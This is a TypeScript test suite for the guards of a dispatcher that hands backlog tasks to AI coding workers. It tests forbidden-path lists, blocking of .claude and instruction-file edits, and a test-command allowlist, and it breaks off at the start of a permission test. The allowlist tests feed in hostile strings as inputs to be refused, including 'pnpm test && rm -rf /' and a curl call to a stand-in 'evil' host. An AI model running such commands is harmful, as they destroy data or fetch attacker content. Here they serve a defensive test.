/**
 * TDD spec for `scripts/backlog/guards.ts`.
 *
 * Runner: `node --import tsx --test scripts/backlog/guards.test.ts`
 *
 * Covers the six dispatch guards from `specs/backlog-task-dispatcher/spec.md` — "Six dispatch
 * guards over the selected task" — in their fixed evaluation order, plus the requeue-vs-block
 * distinction design.md calls out explicitly: an unmet-but-known dependency leaves the task
 * `Queued` (wait/requeue), while an unresolvable dependency id or an exhausted-attempts task is a
 * hard `Blocked` (block). Also covers `resolveTestCommand`, the declared-`Test command:` allowlist
 * this module owns — read by guard 1 here, by `launch.ts` for the worker's Bash grant, and by
 * `close.ts` for the triad.
 */
import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import {
  CLAUDE_DIR_SEGMENTS,
  denyWouldRevoke,
  evaluateGuards,
  findPermissionConflict,
  grantCovers,
  HUMAN_REVIEW_PATHS,
  SUPERVISED_ONLY_PATHS,
  isDeadBashRule,
  LOCAL_FORBIDDEN_PATHS,
  matchesAnyPathPattern,
  matchesPathSegment,
  resolveTaskBase,
  resolveTestCommand,
  SECURITY_PATH_PATTERNS,
  SLOT_EXECUTED_BASENAMES,
  SLOT_EXECUTED_PATHS,
  taskBaseBranch,
  TEST_COMMAND_REFUSED,
} from './guards.js';
import {
  DEFAULT_DISPATCH_LIMITS,
  LANE,
  MODE,
  TASK_STATUS,
  type Board,
  type SettingsAllowRule,
  type SlotRegistry,
  type Task,
} from './types.js';

// ── Fixtures ────────────────────────────────────────────────────────────────

const baseTask = (overrides: Partial<Task> = {}): Task => ({
  id: 'T-1',
  status: TASK_STATUS.QUEUED,
  tier: 'minor',
  lane: LANE.LOCAL,
  path: 'direct',
  mode: MODE.HEADLESS,
  bc: 'backlog',
  filesToTouch: ['backend/src/@app/some-bc/x.service.ts'],
  assignees: [],
  testCommand: 'pnpm test:backlog',
  acceptanceCriteria: [],
  definitionOfDone: [],
  dependsOn: [],
  attempts: 0,
  priority: 1,
  createdAt: 0,
  updatedAt: 0,
  ...overrides,
});

const emptyBoard: Board = { tasksById: {} };

const freeSlots = (): SlotRegistry => ({
  slots: [
    {
      name: 'dispatch-a',
      path: '/slots/a',
      lane: null,
      taskId: null,
      pid: null,
      lockfileHash: null,
    },
    {
      name: 'dispatch-b',
      path: '/slots/b',
      lane: null,
      taskId: null,
      pid: null,
      lockfileHash: null,
    },
    {
      name: 'dispatch-c',
      path: '/slots/c',
      lane: null,
      taskId: null,
      pid: null,
      lockfileHash: null,
    },
  ],
});

// ── The split path criteria (T-31): moved here from close.ts ─────────────────
//
// One criterion, two lists: does the file execute inside the slot during the attempt or the
// close? `SLOT_EXECUTED_PATHS` plus the basename list `SLOT_EXECUTED_BASENAMES` (hard) answer
// yes; `HUMAN_REVIEW_PATHS` (soft) answers no. `LOCAL_FORBIDDEN_PATHS` is the hard list plus the
// local lane's own extras, unchanged by the split.

describe('the split path criteria', () => {
  it('SLOT_EXECUTED_PATHS holds the eleven hard entries', () => {
    assert.deepEqual(SLOT_EXECUTED_PATHS, [
      '.claude/settings.json',
      '.claude/settings.local.json',
      '.claude/hooks/',
      '.claude/scripts/',
      '.husky/',
      'package.json',
      'pnpm-lock.yaml',
      'node_modules/',
      '.backlog/',
      'scripts/packager/',
      'scripts/harness-rules/',
    ]);
  });

  // The second entry the backward enumeration found: the close's mechanical triad runs
  // `pnpm hr:lint-barrels` with `cwd` = the slot, and the root `package.json` maps that script to
  // `tsx scripts/harness-rules/lint-barrels.ts` — the SLOT's copy of that file. The script name is
  // protected (`package.json` is hard), the file it names was not.
  it('SLOT_EXECUTED_PATHS covers the barrels linter the close runs from the slot', () => {
    assert.ok(SLOT_EXECUTED_PATHS.includes('scripts/harness-rules/'));
  });

  // The entry the backward enumeration of design.md decision 1 found (T-31 review): the close's
  // `mirrorRegen` step runs `node scripts/packager/publish.mjs` with `cwd` = the slot, and that
  // script GLOBS `monorepo.mjs`, `backend/*.mjs` and `frontend/*.mjs` inside its OWN directory
  // (`PACKAGER_DIR`, derived from `import.meta.url` — the slot's copy) and spawns every match with
  // the dispatcher's inherited environment.
  it('SLOT_EXECUTED_PATHS covers the packager the close spawns from the slot', () => {
    assert.ok(SLOT_EXECUTED_PATHS.includes('scripts/packager/'));
    assert.ok(!HUMAN_REVIEW_PATHS.some((pattern) => 'scripts/packager/'.includes(pattern)));
  });

  it('HUMAN_REVIEW_PATHS holds the generator package and the process catalog, and nothing else', () => {
    assert.deepEqual(HUMAN_REVIEW_PATHS, ['packages/cli/', '/processes.yaml']);
  });

  // Approval of a process-catalog change is the pull request, so a diff touching a BC's catalog is
  // admitted and marked for human review instead of refused.
  it('reports blueprint/<bc>/processes.yaml as soft (human review)', () => {
    assert.ok(matchesAnyPathPattern('blueprint/iam/processes.yaml', HUMAN_REVIEW_PATHS));
    assert.ok(!matchesAnyPathPattern('blueprint/iam/iam.module.yaml', HUMAN_REVIEW_PATHS));
  });

  // `CLAUDE.md` is HARD on both lanes (T-31 round 2). The premise that demoted it — "a soft-list
  // edit is inert during the attempt" — was measured false in two independent ways: the failure
  // path pushes the whole slot tree to `task/<id>` (`saveWipAndPush`) and the retry's
  // `checkout -B task/<id> origin/task/<id>` restores it, so attempt 2's executor boots reading
  // what attempt 1 wrote; and on the frontier lane no mark of any kind is applied on a failed
  // attempt, because that plan has no `open-pr` step. An instruction file is the one soft
  // candidate whose restoration is a self-instruction channel, so it goes back to hard.
  it('SLOT_EXECUTED_BASENAMES holds CLAUDE.md — hard on both lanes', () => {
    assert.deepEqual(SLOT_EXECUTED_BASENAMES, ['CLAUDE.md']);
  });

  // The soft basename list is GONE, not emptied: `LOCAL_FORBIDDEN_BASENAMES` used to be derived
  // from it (`[...HUMAN_REVIEW_BASENAMES]`), which made any future soft basename a local refusal
  // by accident. One hard basename list, applied on both branches, has no such coupling.
  it('exports no soft basename list any more', async () => {
    const guards = (await import('./guards.js')) as Record<string, unknown>;
    assert.equal(guards.HUMAN_REVIEW_BASENAMES, undefined);
    assert.equal(guards.LOCAL_FORBIDDEN_BASENAMES, undefined);
  });

  it('LOCAL_FORBIDDEN_PATHS is the hard list plus the local lane extras, byte-for-byte', () => {
    assert.deepEqual(LOCAL_FORBIDDEN_PATHS, [
      ...SLOT_EXECUTED_PATHS,
      '.claude/',
      'scripts/',
      '.git/',
    ]);
  });

  // A FIFTH list (T-44), read by guard 1d only — see that guard's own describe block below for
  // the matcher it needs. Anchoring the content here gives the `export` a real reader: nothing
  // else in this suite imports `CLAUDE_DIR_SEGMENTS` by name.
  it('CLAUDE_DIR_SEGMENTS holds one entry, a bare segment with no trailing slash', () => {
    assert.deepEqual(CLAUDE_DIR_SEGMENTS, ['.claude']);
  });
});

// ── Guard 1: missing triage ───────────────────────────────────────────────────

describe('evaluateGuards — guard 1: missing triage', () => {
  for (const missing of ['tier', 'lane', 'path', 'mode'] as const) {
    it(`blocks when ${missing} is missing`, () => {
      const task = baseTask({ [missing]: undefined });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'missing-triage');
        assert.match(result.comment, /sin triage/i);
        if (missing === 'mode') {
          assert.match(result.comment, /mode/i);
        }
      }
    });
  }
});

// ── T-6: guard 1 also refuses a tier:medium task on lane:local ───────────────
//
// Measured open: `worker-edit.ts --subtask`'s own label validator only ever refused tier:complex on
// lane:local, so a tier:medium subtask reached the board, guard 1 let it through too, and
// `resolveLane` only threw LATER — after a slot was already taken (`dispatch-failed`). tier:complex
// keeps its own dedicated guard 2 (`complex-on-local`) unchanged — see the last case below.

describe('evaluateGuards — guard 1: lane:local requires tier:minor', () => {
  it('blocks tier:medium + lane:local, naming the mismatch', () => {
    const task = baseTask({ tier: 'medium', lane: LANE.LOCAL });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'tier-lane-mismatch');
      assert.match(result.comment, /tier:minor/);
    }
  });

  it('lets tier:minor + lane:local through unaffected', () => {
    assert.deepEqual(
      evaluateGuards(baseTask(), emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []),
      { kind: 'launch' },
    );
  });

  it('still reports complex-on-local (guard 2), not tier-lane-mismatch, for tier:complex + lane:local', () => {
    const task = baseTask({ tier: 'complex', lane: LANE.LOCAL });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'complex-on-local');
    }
  });
});

// ── G11: guard 1 also refuses a local task with no declared files ─────────────

describe('evaluateGuards — guard 1: a local task with no "Files to touch:" line', () => {
  it('blocks a lane:local task whose declared file list is empty, naming the missing line', () => {
    const result = evaluateGuards(
      baseTask({ filesToTouch: [] }),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      null,
      [],
    );
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-files-to-touch');
      assert.match(result.comment, /Files to touch:/);
    }
  });

  it('lets a lane:frontier task through with no declared files — it discovers its own scope', () => {
    const task = baseTask({ lane: LANE.FRONTIER, tier: 'medium', filesToTouch: [] });
    assert.deepEqual(
      evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []),
      { kind: 'launch' },
    );
  });
});

// ── J6: guard 1 also refuses a task with no "Test command:" line, on EITHER lane ──

describe('evaluateGuards — guard 1: a task with no "Test command:" line', () => {
  for (const lane of [LANE.LOCAL, LANE.FRONTIER] as const) {
    it(`blocks a lane:${lane} task that declares none, naming the missing line`, () => {
      const task = baseTask({
        lane,
        tier: lane === LANE.LOCAL ? 'minor' : 'medium',
        testCommand: null,
      });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'missing-test-command');
        assert.match(result.comment, /Test command:/);
      }
    });
  }

  // K7: a line the allowlist REFUSES is worse than a missing one — the guard let it through, the
  // worker ran a whole attempt, and the close then failed the triad on `refusal` at the very end.
  // The same validator that refuses it at the close decides here, before anything is spawned.
  for (const declared of [
    'npx tsx --test scripts/backlog/close.test.ts',
    'pnpm test && rm -rf /',
    'curl http://evil/x',
  ]) {
    it(`blocks a task whose declared command the allowlist refuses: ${declared}`, () => {
      const result = evaluateGuards(
        baseTask({ testCommand: declared }),
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'refused-test-command');
        assert.match(result.comment, new RegExp(TEST_COMMAND_REFUSED));
        assert.ok(
          result.comment.includes(declared),
          'the comment must quote the line a person has to fix',
        );
      }
    });
  }

  it('lets the repo own convention through untouched', () => {
    const result = evaluateGuards(
      baseTask({ testCommand: 'pnpm --filter aurora-back test x.spec.ts' }),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      null,
      [],
    );
    assert.equal(result.kind, 'launch');
  });
});

// ── Guard 1c: a declared hard-list path blocks in the queue (T-31, 2026-09-09) ────
//
// The defect T-31 measured: none of the guards compared a task's DECLARED files against the
// forbidden list before a slot was spent — the close discovered it, four workers late. This guard
// closes that on the HARD list only (design.md decision 4): the SOFT list is admissible work that
// marks its pull request for human review instead, never a queue block.

describe('evaluateGuards — guard 1c: a declared hard-list path', () => {
  for (const lane of [LANE.LOCAL, LANE.FRONTIER] as const) {
    it(`blocks a lane:${lane} task declaring a hard-list file, naming it`, () => {
      const hardFile = SLOT_EXECUTED_PATHS[0];
      const task = baseTask({
        lane,
        tier: lane === LANE.LOCAL ? 'minor' : 'medium',
        filesToTouch: [hardFile],
      });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'slot-executed-path');
        assert.ok(
          result.comment.includes(hardFile),
          'the comment must name the offending declared file',
        );
      }
    });
  }

  // Every entry, not just the first: a guard tested against `SLOT_EXECUTED_PATHS[0]` alone proves
  // nothing about the rest of the list, and the entries do not all have the same shape — some are
  // exact files, some are directory prefixes. The loop is over the list itself so it keeps
  // covering every entry when one is added.
  for (const pattern of SLOT_EXECUTED_PATHS) {
    const declared = pattern.endsWith('/') ? `${pattern}whatever.ts` : pattern;
    it(`blocks a task declaring ${declared}`, () => {
      const task = baseTask({ filesToTouch: [declared] });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'slot-executed-path');
      }
    });
  }

  // The matcher lowercases both sides, so a declaration that differs only in casing is the same
  // declaration. A case-sensitive match would let `Package.json` through the queue.
  it('blocks a declaration that differs from the pattern only in casing', () => {
    const task = baseTask({ filesToTouch: ['Backend/Package.json'] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'slot-executed-path');
    }
  });

  // A DIRECTORY declaration (trailing `/`, the shape `close.ts`'s `isDeclared` reads as "the whole
  // subtree is mine") REACHES every hard entry under it, so the guard must see it. A plain
  // substring match does not: `.claude/` does not contain `.claude/settings.json`, so `- .claude/`
  // used to sail past guard 1c and be discovered at close instead — the exact cost this guard
  // exists to save.
  // A directory declaration is a directory declaration whether or not the person typing it
  // remembered the trailing slash. Gating the containment direction on `endsWith('/')` let
  // `- .claude` and `- scripts` — the shapes a `Files to touch:` list is actually written in —
  // sail past guard 1c, which is exactly the wasted worker this guard exists to prevent. The
  // declaration is normalised to a directory prefix instead, so `.claude` reaches
  // `.claude/settings.json` the same way `.claude/` does.
  for (const declared of ['.claude/', 'scripts/', '.claude/hooks/', '.claude', 'scripts', '.backlog']) {
    it(`blocks a directory declaration that covers a hard entry: ${declared}`, () => {
      const task = baseTask({ filesToTouch: [declared] });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'slot-executed-path');
      }
    });
  }

  // The reverse direction matches on SEGMENT boundaries, so a declaration that is a bare textual
  // prefix of a pattern is not a declaration of it: `package` prefixes `package.json` but names the
  // directory `package/`, which no hard entry lives under, and `pnpm-lock` does the same to
  // `pnpm-lock.yaml`. Both inputs are real prefixes of a hard entry, so dropping the boundary and
  // matching on a raw `startsWith` turns these green tests red — which is what makes them cover
  // the rule instead of merely running past it (mutation-checked, T-31 round 2: the previous
  // version of this test used `packages/cli/src/generator.ts`, which prefixes nothing and stayed
  // green with the whole direction deleted).
  for (const declared of ['package', 'pnpm-lock']) {
    it(`does not block the bare prefix declaration ${declared}, which no hard entry lives under`, () => {
      const task = baseTask({ filesToTouch: [declared] });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.notEqual(result.kind, 'block');
    });
  }

  // The instruction file is HARD again on both lanes (T-31 round 2), and guard 1c blocks a task
  // that declares it — matched by BASENAME at any depth, and case-insensitively, exactly as
  // `checkScope` matches it against the real diff.
  for (const declared of ['CLAUDE.md', 'backend/CLAUDE.md', 'frontend/claude.md']) {
    it(`blocks a task declaring the instruction file ${declared}`, () => {
      const task = baseTask({ filesToTouch: [declared] });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'slot-executed-path');
        assert.ok(result.comment.includes(declared));
      }
    });
  }

  // The basename is a WHOLE-NAME match, not a substring: a file whose name merely contains it is
  // ordinary work.
  it('does not block a declaration whose name only contains the instruction-file name', () => {
    const task = baseTask({ filesToTouch: ['docs/claude.mdx'] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.notEqual(result.kind, 'block');
  });

  it('does not block a task declaring only soft-list files — admissible, marks the PR instead', () => {
    const task = baseTask({ filesToTouch: [HUMAN_REVIEW_PATHS[0]] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.notEqual(result.kind, 'block');
  });

  it('does not fire on a task declaring no files at all', () => {
    const task = baseTask({ lane: LANE.FRONTIER, tier: 'medium', filesToTouch: [] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.notEqual(result.kind, 'block');
  });

  it('reports missing triage before a declared hard-list path (guard 1 runs first)', () => {
    const task = baseTask({ lane: undefined, filesToTouch: [SLOT_EXECUTED_PATHS[0]] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-triage');
    }
  });

  it('reports the block before a no-free-slot wait, never the other way round', () => {
    const busySlots: SlotRegistry = {
      slots: [
        {
          name: 'dispatch-a',
          path: '/slots/a',
          lane: LANE.LOCAL,
          taskId: 'T-99',
          pid: 1,
          lockfileHash: 'x',
        },
      ],
    };
    const task = baseTask({ filesToTouch: [SLOT_EXECUTED_PATHS[0]] });
    const result = evaluateGuards(
      task,
      emptyBoard,
      busySlots,
      { ...DEFAULT_DISPATCH_LIMITS, capacity: { [LANE.LOCAL]: 1, [LANE.FRONTIER]: 2 } },
      null,
      [],
    );
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'slot-executed-path');
    }
  });
});

// ── Guard 1d: a declared `.claude/` path blocks in the queue (T-44, 2026-09-10) ────
//
// Measured fact this guard is built on: a dispatched worker runs under `--permission-mode
// dontAsk`. Under that mode, an Edit/Write on ANY path carrying a `.claude/` segment is DENIED
// with `decision_reason_type: mode`, under EVERY permission rule shape tried (`Edit(./**)`,
// `Edit(**)`, `Edit(**/.claude/**)`, `Edit(**/.claude/skills/**)`, the exact relative path, the
// exact absolute path) — `claude -p` probes on a temporary repo, 2026-09-10. Two controls PASS
// with `Edit(./**)` on the same run (`sub/plain/a.md`, `sub/.hidden/a.md`), so the trigger is the
// NAME `.claude`, not "hidden directory". Real-world evidence:
// `.backlog/.dispatch/T-41/intento-1/stream.jsonl` holds three Edit/Write denials on
// `frontend/.claude/skills/catalyst-form-composer-auditor/SKILL.md` and one successful Edit on
// `frontend/src/main.ts`, in the same run with the same allow list. No lane settings change can
// fix this — the task must run in an interactive session, which is exactly what guard 1d's
// comment tells a person to do.

// Guard 1e refuses the two core packages on BOTH lanes, and for a cause no other list here shares:
// nothing in the slot executes them and the harness does not refuse the write — the DECISION is
// architectural, so it needs a person while it is being made. T-94 measured what happens without
// this: the framework change was written, the consumer could not compile it, and the attempt ended
// in a `needs-guidance` question after a whole frontier slot was spent.

describe('evaluateGuards — guard 1e: a declared supervised-only path', () => {
  for (const lane of [LANE.LOCAL, LANE.FRONTIER] as const) {
    for (const declared of [
      'packages/core-back/src/domain/decorators/tenant-constraint.decorator.ts',
      'packages/core-front/src/lib/index.ts',
      'packages/core-back/',
      'scripts/backlog/guards.ts',
      'scripts/backlog/',
    ]) {
      it(`blocks a lane:${lane} task declaring ${declared}, naming it and the cause`, () => {
        const task = baseTask({
          lane,
          tier: lane === LANE.LOCAL ? 'minor' : 'medium',
          filesToTouch: [declared],
        });
        const result = evaluateGuards(
          task,
          emptyBoard,
          freeSlots(),
          DEFAULT_DISPATCH_LIMITS,
          null,
          [],
        );
        assert.equal(result.kind, 'block');
        if (result.kind === 'block') {
          assert.equal(result.reason, 'supervised-only-path');
          assert.ok(
            result.comment.includes(declared),
            'the comment must name the offending declared file',
          );
          assert.match(result.comment, /sesión interactiva/i);
        }
      });
    }
  }

  // The two causes behind SUPERVISED_ONLY_PATHS are different (framework vs. dispatcher sources),
  // and the comment a person reads in a `Blocked` task must name the one that actually applies —
  // never the other, which would misdirect the release flow of section 10.
  it('names the framework cause for a core package, and not the dispatcher cause', () => {
    const task = baseTask({
      lane: LANE.FRONTIER,
      tier: 'medium',
      filesToTouch: ['packages/core-back/src/domain/decorators/tenant-constraint.decorator.ts'],
    });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.match(result.comment, /consumidor/i);
      assert.doesNotMatch(result.comment, /despachador/i);
    }
  });

  it('names the dispatcher cause for scripts/backlog/, and not the framework cause', () => {
    const task = baseTask({
      lane: LANE.FRONTIER,
      tier: 'medium',
      filesToTouch: ['scripts/backlog/guards.ts'],
    });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.match(result.comment, /despachador/i);
      assert.doesNotMatch(result.comment, /consumidor/i);
    }
  });

  // The generator package stays SOFT — admitted and marked, never blocked. Guard 1e must not widen
  // to `packages/` wholesale: that would refuse the mechanical, local changes the soft list exists
  // to admit.
  it('does not block a task declaring packages/cli, which stays on the soft list', () => {
    const task = baseTask({
      lane: LANE.FRONTIER,
      tier: 'medium',
      filesToTouch: ['packages/cli/src/templates/codegen/foo.eta'],
    });
    const result = evaluateGuards(
      task,
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      null,
      [],
    );
    assert.notEqual(result.kind, 'block');
  });

  it('SUPERVISED_ONLY_PATHS holds the two core packages plus the dispatcher sources, and nothing else', () => {
    assert.deepEqual(SUPERVISED_ONLY_PATHS, [
      'packages/core-back/',
      'packages/core-front/',
      'scripts/backlog/',
    ]);
  });

  // The two lists answer different questions and must not be conflated: a supervised-only path is
  // refused outright, a soft-list path is admitted and marked. An entry in both would make the
  // classification order decide the verdict.
  it('no path is both supervised-only and human-review', () => {
    for (const supervised of SUPERVISED_ONLY_PATHS) {
      assert.ok(
        !HUMAN_REVIEW_PATHS.some((soft) => supervised.includes(soft) || soft.includes(supervised)),
        `${supervised} must not overlap the soft list`,
      );
    }
  });
});

describe('evaluateGuards — guard 1d: a declared ".claude" path', () => {
  for (const lane of [LANE.LOCAL, LANE.FRONTIER] as const) {
    it(`blocks a lane:${lane} task declaring a ".claude" file, naming it and the cause`, () => {
      const claudeFile = '.claude/skills/catalyst-backlog/SKILL.md';
      const task = baseTask({
        lane,
        tier: lane === LANE.LOCAL ? 'minor' : 'medium',
        filesToTouch: [claudeFile],
      });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'claude-dir-path');
        assert.ok(
          result.comment.includes(claudeFile),
          'the comment must name the offending declared file',
        );
        assert.match(result.comment, /dontAsk/);
        assert.match(result.comment, /sesión interactiva/i);
      }
    });
  }

  // T-44 round 2 measured `declarationReachesPathPattern` (guard 1c's substring/containment
  // matcher) wrong for THIS list: its forward direction requires the declaration to literally
  // contain the pattern text `.claude/`, trailing slash included, so a NESTED directory declared
  // WITHOUT one — `frontend/.claude`, the exact shape T-41 used — matched neither direction and
  // sailed straight through the guard. `matchesPathSegment` (a sibling of `matchesBasename`, split
  // on `/` the same way) replaces it here. Tested directly against the exported matcher, isolated
  // from guard ORDER: a bare root-level `.claude` also reaches `SLOT_EXECUTED_PATHS` by
  // containment (`.claude/hooks/`, `.claude/settings.json`, …), so through `evaluateGuards` it is
  // guard 1c that fires first and reports `slot-executed-path` — see that guard's own describe
  // block above, which already covers this exact declaration. What matters for guard 1d itself is
  // that its OWN predicate says true for every one of these five forms, root-level or nested, with
  // or without a trailing slash — which is what this asserts, unconfounded by which guard wins the
  // race for the bare case.
  for (const declared of [
    'backend/.claude/',
    'backend/.claude',
    'frontend/.claude',
    'frontend/.claude/skills',
    '.claude',
  ]) {
    it(`matchesPathSegment reaches the declared path ${declared}`, () => {
      assert.equal(matchesPathSegment(declared, CLAUDE_DIR_SEGMENTS), true);
    });
  }

  // End to end via `evaluateGuards`, for the forms that reach ONLY guard 1d — a nested `.claude`
  // never collides with guard 1c's root-anchored hard list, so these confirm the real dispatch
  // verdict, not just the predicate.
  const nestedForms = [
    'backend/.claude/',
    'backend/.claude',
    'frontend/.claude',
    'frontend/.claude/skills',
  ];
  for (const declared of nestedForms) {
    it(`blocks the declared path ${declared}`, () => {
      const task = baseTask({ filesToTouch: [declared] });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.equal(result.kind, 'block');
      if (result.kind === 'block') {
        assert.equal(result.reason, 'claude-dir-path');
      }
    });
  }

  // The real-world case that hit: the segment is not at the repo root, and carries no trailing
  // slash — the full path to the file, not just its containing directory.
  it('blocks a nested ".claude" path, not only a root-level one', () => {
    const nestedFile = 'frontend/.claude/skills/catalyst-form-composer-auditor/SKILL.md';
    const task = baseTask({ filesToTouch: [nestedFile] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'claude-dir-path');
      assert.ok(result.comment.includes(nestedFile));
    }
  });

  // The same round measured a false POSITIVE alongside the false negative above: the substring
  // matcher blocked `notes.claude/file.md`, which carries no `.claude` path COMPONENT at all —
  // the text `.claude` is glued to the end of `notes`, not a segment on its own. A near-miss that
  // merely CONTAINS the letters must pass, on either side of the `/`.
  const nearMisses = ['src/dotclaude/', 'a/.claudex/', 'my.claude-notes/', 'notes.claude/file.md'];

  for (const nearMiss of nearMisses) {
    it(`matchesPathSegment does not reach the near-miss ${nearMiss}`, () => {
      assert.equal(matchesPathSegment(nearMiss, CLAUDE_DIR_SEGMENTS), false);
    });
  }

  for (const nearMiss of nearMisses) {
    it(`does not block the near-miss declared path ${nearMiss}`, () => {
      const task = baseTask({ filesToTouch: [nearMiss] });
      const result = evaluateGuards(
        task,
        emptyBoard,
        freeSlots(),
        DEFAULT_DISPATCH_LIMITS,
        null,
        [],
      );
      assert.notEqual(result.kind, 'block');
    });
  }

  // `baseTask()`'s default `filesToTouch` (`backend/src/@app/some-bc/x.service.ts`) does not even
  // contain the substring `claude`, so on its own this test cannot tell a correct matcher from a broken
  // one — a gap T-44 round 2 measured directly (mutating `CLAUDE_DIR_SEGMENTS` to `['claude']`
  // left every test in this file green). The near-miss fixtures above and the list-content
  // assertion below are what actually discriminate; this one stays as the ordinary "an unrelated
  // task launches" case.
  it('does not block a task with no ".claude" path declared', () => {
    const result = evaluateGuards(
      baseTask(),
      emptyBoard,
      freeSlots(),
      DEFAULT_DISPATCH_LIMITS,
      null,
      [],
    );
    assert.equal(result.kind, 'launch');
  });

  it('reports missing triage before a declared ".claude" path (guard 1 runs first)', () => {
    const task = baseTask({ lane: undefined, filesToTouch: ['.claude/skills/x/SKILL.md'] });
    const result = evaluateGuards(task, emptyBoard, freeSlots(), DEFAULT_DISPATCH_LIMITS, null, []);
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'missing-triage');
    }
  });

  // The refusal must happen BEFORE a slot is taken: even with zero free slots, the verdict is the
  // `.claude` block, never the wait-for-slot reason.
  it('reports the block before a no-free-slot wait, never the other way round', () => {
    const busySlots: SlotRegistry = {
      slots: [
        {
          name: 'dispatch-a',
          path: '/slots/a',
          lane: LANE.LOCAL,
          taskId: 'T-99',
          pid: 1,
          lockfileHash: 'x',
        },
      ],
    };
    const task = baseTask({ filesToTouch: ['.claude/skills/x/SKILL.md'] });
    const result = evaluateGuards(
      task,
      emptyBoard,
      busySlots,
      { ...DEFAULT_DISPATCH_LIMITS, capacity: { [LANE.LOCAL]: 1, [LANE.FRONTIER]: 2 } },
      null,
      [],
    );
    assert.equal(result.kind, 'block');
    if (result.kind === 'block') {
      assert.equal(result.reason, 'claude-dir-path');
    }
  });
});

// ── Guard 1b: permission composition (BOTH lanes) ─────────────────────────────
//
// R2 (round 10): this refusal used to live in `buildLaunch`, which runs AFTER the slot is acquired
// and the attempt directory is created — so a conflict only a person can resolve cost a worktree
// slot, an attempt and a `dispatch-failed` block. It is a property of the task and the settings
// files the launch reads, knowable before anything is taken, so it belongs with the other guard-1
// checks. It was also frontier-only, because `--bare` was read as "the local lane loads no settings
// source" — measured wrong in T-5, so the local lane composes the same lists now.

/** Loaded allow rules tagged with the settings file they came from — the shape guard 1b compares. */
const projectRules = (...rules: string[]): SettingsAllowRule[] =>
  rules.map((rule) => ({ rule, source: 'project' as const }));
const userRules = (...rules: string[]): SettingsAllowRule[] =>
  rules.map((rule) => ({ rule, source: 'user' as const }));

/** The frontier lane's shipped shape, reduced to what the coverage comparison needs. */
const frontierGrants = (...extra: string[]): string[] => [
  'Read',
  'Grep',
  'Glob',
  'Edit(./**)',
  'Write(./**)',
  'Bash(openspec:*)',
  'Bash(pnpm --filter * test)',
  'Bash(pnpm --filter * test *)',
  ...extra,
];

describe('evaluateGuards — guard 1b: a settings rule broader than one the launch grants', () => {
